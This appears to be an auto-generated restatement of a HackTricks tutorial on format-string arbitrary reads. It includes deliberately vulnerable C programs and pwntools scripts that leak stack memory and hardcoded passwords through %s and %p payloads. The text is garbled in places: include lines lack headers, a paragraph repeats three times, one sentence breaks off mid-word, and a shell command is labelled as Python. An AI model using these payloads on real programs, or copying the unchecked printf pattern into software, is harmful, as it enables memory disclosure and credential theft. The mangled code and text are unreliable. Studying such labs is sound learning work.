# Format Strings - Arbitrary Read Example

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-9894BB95FABEBC12`
> Repository: shishirsub10/hacktricks
> Original path: binary-exploitation/format-strings/format-strings-arbitrary-read-example.md
> Source: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/binary-exploitation/format-strings/format-strings-arbitrary-read-example.md
> License: custom/see LICENSE
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `format_string`
**Platform:** Unknown
**Difficulty:** 

## Description

The offset is 11 because setting several As and brute-forcing with a loop offsets from 0 to 50 found that at offset 11 and with 5 extra chars (pipes | in our case), it's possible to control a full address. I used %11$p with padding until I so that the address was all 0x4141414141414141 The format string payload is BEFORE the address because the printf stops reading at a null byte, so if we send the address and then the format string, the printf will never reach the format string as a null byte will be found before The address selected is 0x00400000 because it's where the binary starts (no PIE)

## Concept

The offset is 11 because setting several As and brute-forcing with a loop offsets from 0 to 50 found that at offset 11 and with 5 extra chars (pipes | in our case), it's possible to control a full address. I used %11$p with padding until I so that the address was all 0x4141414141414141 The format string payload is BEFORE the address because the printf stops reading at a null byte, so if we send the address and then the format string, the printf will never reach the format string as a null byte will be found before The address selected is 0x00400000 because it's where the binary starts (no PIE)

## Objective

Reproduce the documented solution for Format Strings - Arbitrary Read Example and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Code
- Code (command 2)
- Exploit
- Read passwords

## Tools

python, pwntools, strings

## Phases

### analysis: Code

Compile it with:

```c
#include 

int main(void) {
    char buffer[30];
    
    fgets(buffer, sizeof(buffer), stdin);

    printf(buffer);
    return 0;
}
```

### analysis: Code (command 2)

Compile it with:

```python
clang -o fs-read fs-read.c -Wno-format-security -no-pie
```

### exploitation: Exploit

The offset is 11 because setting several As and brute-forcing with a loop offsets from 0 to 50 found that at offset 11 and with 5 extra chars (pipes | in our case), it's possible to control a full address. I used %11$p with padding until I so that the address was all 0x4141414141414141 The format string payload is BEFORE the address because the printf stops reading at a null byte, so if we send the address and then the format string, the printf will never reach the format string as a null byte w

```python
from pwn import *

p = process('./fs-read')

payload = f"%11$s|||||".encode()
payload += p64(0x00400000)

p.sendline(payload)
log.info(p.clean())
```

### analysis: Read passwords

Compile it with:

```c
#include 
#include 

char bss_password[20] = "hardcodedPassBSS"; // Password in BSS

int main() {
    char stack_password[20] = "secretStackPass"; // Password in stack
    char input1[20], input2[20];

    printf("Enter first password: ");
    scanf("%19s", input1);
    
    printf("Enter second password: ");
    scanf("%19s", input2);

    // Vulnerable printf
    printf(input1);
    printf("\n");
    
    // Check both passwords
    if (strcmp(input1, stack_password) == 0 && strcmp(input2, bss_password) == 0) {
        printf("Access Granted.\n");
    } else {
        printf("Access Denied.\n");
    }

    return 0;
}
```

### analysis: Read passwords (command 2)

Compile it with:

```bash
clang -o fs-read fs-read.c -Wno-format-security
```

### analysis: Read from stack

The stack_password will be stored in the stack because it's a local variable, so just abusing printf to show the content of the stack is enough. This is an exploit to BF the first 100 positions to leak the passwords form the stack: In the image it's possible to see that we can leak the password from the stack in the 10th position:

```python
from pwn import *

for i in range(100):
    print(f"Try: {i}")
    payload = f"%{i}$s\na".encode()
    p = process("./fs-read")
    p.sendline(payload)
    output = p.clean()
    print(output)
    p.close()
```

**Expected:** show the content of the stack is enough.

### analysis: Read data

Running the same exploit but with %p instead of %s it's possible to leak a heap address from the stack at %25$p. Moreover, comparing the leaked address (0xaaaab7030894) with the position of the password in memory in that process we can obtain the addresses difference: Now it's time to find how to control 1 address in the stack to access it from the second format string vulnerability: And it's possible to see that in the try 14 with the used passing we can control an address:

```python
from pwn import *

def leak_heap(p):
    p.sendlineafter(b"first password:", b"%5$p")
    p.recvline()
    response = p.recvline().strip()[2:] #Remove new line and "0x" prefix
    return int(response, 16)

for i in range(30):
    p = process("./fs-read")

    heap_leak_addr = leak_heap(p)
    print(f"Leaked heap: {hex(heap_leak_addr)}")

    password_addr = heap_leak_addr - 0x126a

    print(f"Try: {i}")
    payload = f"%{i}$p|||".encode()
    payload += b"AAAAAAAA"
    
    p.sendline(payload)
    output = p.clean()
    print(output.decode("utf-8"))
    p.close()
```

## Source

- Repository: `shishirsub10/hacktricks`
- Path: `binary-exploitation/format-strings/format-strings-arbitrary-read-example.md`
- Commit: `fcad8c5032a6cd8acbc7efe7ec98c91c36953915`
- URL: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/binary-exploitation/format-strings/format-strings-arbitrary-read-example.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
